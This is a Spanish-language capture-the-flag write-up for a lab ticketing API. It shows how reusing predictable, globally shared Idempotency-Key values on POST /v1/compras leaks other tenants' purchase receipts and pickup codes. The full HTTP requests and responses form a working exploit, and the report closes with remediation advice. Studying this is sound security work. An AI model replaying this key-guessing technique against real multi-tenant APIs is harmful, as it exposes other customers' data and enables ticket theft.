# Reto 74 · API · «Puesto reservado: Boletas Iguaque» (46 pts) — Reporte #350

- **Evento:** CTF Noche Bug-ena de VDP.DO · Grupo AREPATECH
- **Reto / cid:** 74 / 82 (API, 46 pts)
- **Reporte:** #350 · REPORTE ACEPTADO · EXCELENTE (100 %)
- **Enviado por:** Daniel (@nosedimetuxd) · 23 dic 2026, 16:01:16 GMT-5
- **Estado:** Resuelto por el grupo (puntos canjeados)

> **Veredicto de Meow-Meow:** El reporte se aceptó.

---
# Fuga de comprobantes entre inquilinos por clave de idempotencia global (`Idempotency-Key` en `POST /v1/compras`) — Boletas Iguaque

**Flag / Código de retiro:** `VDP{lote8_a19_ojkg94symeizui}`

## Resumen

La API `Boletas Iguaque · API v1` implementa reintentos seguros en `POST /v1/compras` mediante la cabecera `Idempotency-Key`. Sin embargo, la caché/almacén de claves de idempotencia es **global para toda la plataforma** en lugar de estar aislada por organización (`cuenta`), y además el propio contrato (`/v1/openapi.yaml`) recomienda un formato predecible y secuencial (`EV-AAAAMMDD-NNN`, basado en la fecha del evento y el contador público `pedidos` de `GET /v1/eventos`).

Cuando una organización autenticada (`Casa Cultural Quinua`, llave `iguaque-quinua-2026`) envía `POST /v1/compras` reutilizando una `Idempotency-Key` ya usada por otra organización, el servidor devuelve `201 Created` con `Idempotency-Replayed: true` y entrega el **comprobante completo perteneciente al otro inquilino**, incluyendo su `codigo_retiro` (suficiente para reclamar las boletas en taquilla). Usando `EV-20270109-004` para el evento `IG-34` (*Cantos de la laguna*), se obtuvo el comprobante `BI-5109` de `Comparsa Chusque` con la flag `VDP{lote8_a19_ojkg94symeizui}`.

---

## Pasos para reproducir

### 1. Consultar eventos y compras propias (contraste explícito del control de acceso)

1. **Consultar `GET /v1/compras` con la llave de `Casa Cultural Quinua`:**
  ```http
  GET /v1/compras HTTP/2
  Host: 4c67f8bde524.vpd.do
  Authorization: Bearer iguaque-quinua-2026
  ```

**Respuesta (`200 OK`):** devuelve únicamente la compra propia `BI-5104` (`clave: "EV-20261205-004"`).
2. **Intentar consultar directamente una compra ajena (`GET /v1/compras/BI-5109`):**
  ```http
  GET /v1/compras/BI-5109 HTTP/2
  Host: 4c67f8bde524.vpd.do
  Authorization: Bearer iguaque-quinua-2026
  ```

**Respuesta (`404 Not Found`):**
  ```json
  {"error":{"code":404,"codigo":"no_encontrado","detalle":"No hay una compra con ese código en su cuenta."}}
  ```

Esto confirma que los endpoints `GET` sí aíslan las compras por cuenta.
3. **Consultar la cartelera pública (`GET /v1/eventos`):**
  ```http
  GET /v1/eventos HTTP/2
  Host: 4c67f8bde524.vpd.do
  ```

Para el evento objetivo **Cantos de la laguna** se observa:
  ```json
  {
    "codigo": "IG-34",
    "nombre": "Cantos de la laguna",
    "lugar": "Plaza de la Garza",
    "fecha": "2027-01-09",
    "precio": 35000,
    "estado": "en venta",
    "disponibles": 412,
    "pedidos": 6
  }
  ```

Siguiendo la convención `EV-AAAAMMDD-NNN` del contrato (`openapi.yaml`), los 6 pedidos previos corresponden a `EV-20270109-001` hasta `EV-20270109-006`.

### 2. Reproducir la fuga de comprobantes mediante `POST /v1/compras`

Al enviar `POST /v1/compras` autenticado como `Casa Cultural Quinua` con `Idempotency-Key: EV-20270109-004`:

**Petición completa:**

```http
POST /v1/compras HTTP/2
Host: 4c67f8bde524.vpd.do
Authorization: Bearer iguaque-quinua-2026
Content-Type: application/json
Idempotency-Key: EV-20270109-004

{"evento": "IG-34", "boletas": 1}
```

**Respuesta observada (`201 Created`):**

```http
HTTP/2 201
Idempotency-Replayed: true
Content-Type: application/json
```

```json
{
  "compra": "BI-5109",
  "cuenta": "Comparsa Chusque",
  "correo": "viajes@chusque.example",
  "evento": {
    "codigo": "IG-34",
    "nombre": "Cantos de la laguna",
    "fecha": "2027-01-09"
  },
  "boletas": 38,
  "total": 1330000,
  "codigo_retiro": "VDP{lote8_a19_ojkg94symeizui}",
  "creada": "2026-12-15T09:27:00-05:00",
  "clave": "EV-20270109-004"
}
```

*(Nota: al probar `EV-20270109-001` a `EV-20270109-006`, el servidor también devolvió los comprobantes `BI-5106` de `Tertulia Mortiño`, `BI-5107` de `Taller Uchuva`, `BI-5108` de `Grupo Lulo`, `BI-5111` de `Tertulia Mortiño` y `BI-5113` de `Taller Uchuva`, todos con `Idempotency-Replayed: true`).*

---

## Impacto

- **Robo de boletas en taquilla:** como las boletas se reclaman presentando únicamente el `codigo_retiro`, cualquier organización autenticada puede obtener los códigos de retiro de otras organizaciones y reclamar sus boletas sin pagarlas.
- **Exposición de datos comerciales entre inquilinos:** el comprobante devuelto filtra el nombre de la organización compradora, correo electrónico (`viajes@chusque.example`), cantidad de boletas, monto total y fecha de compra.
- **Alcance transversal:** el fallo afecta a cualquier compra realizada por cualquier cliente cuya `Idempotency-Key` siga el patrón recomendado por la documentación (`EV-AAAAMMDD-NNN`).

---

## Remediación sugerida

### Corrección de la causa raíz (servidor)

1. **Aislar la clave de idempotencia por cuenta/inquilino (`(cuenta_id, idempotency_key)`):**
  - La llave primaria o índice único de la tabla/caché de idempotencia debe ser compuesta: `(cuenta_id, idempotency_key)` (o incluir el identificador autenticado del cliente en la clave de caché). De este modo, una clave enviada por `Casa Cultural Quinua` jamás puede coincidir con una clave registrada por `Comparsa Chusque`.

2. **Vincular la clave de idempotencia al método, ruta y hash del cuerpo (`payload_hash`):**
  - Almacenar un digest SHA-256 del cuerpo de la petición junto a `(cuenta_id, idempotency_key)`. Si el mismo cliente reutiliza una clave con un cuerpo distinto (por ejemplo, distinto `evento` o `boletas`), rechazar la petición con `422 Unprocessable Entity` o `409 Conflict`.

### Controles adicionales de defensa en profundidad

1. **Recomendar `Idempotency-Key` aleatorias (UUID v4) en la documentación (`openapi.yaml`):**
  - Eliminar la recomendación del formato secuencial predecible `EV-AAAAMMDD-NNN` y recomendar UUIDs v4 generados por el cliente.

2. **Verificación adicional en taquilla:** además del `codigo_retiro`, validar identidad del representante o documento de la organización al entregar cantidades grandes de boletas.

---

## Referencias

- **CWE-639:** *Authorization Bypass Through User-Controlled Key*
- **CWE-200:** *Exposure of Sensitive Information to an Unauthorized Actor*
- **OWASP API Security Top 10 (API1:2023):** *Broken Object Level Authorization*
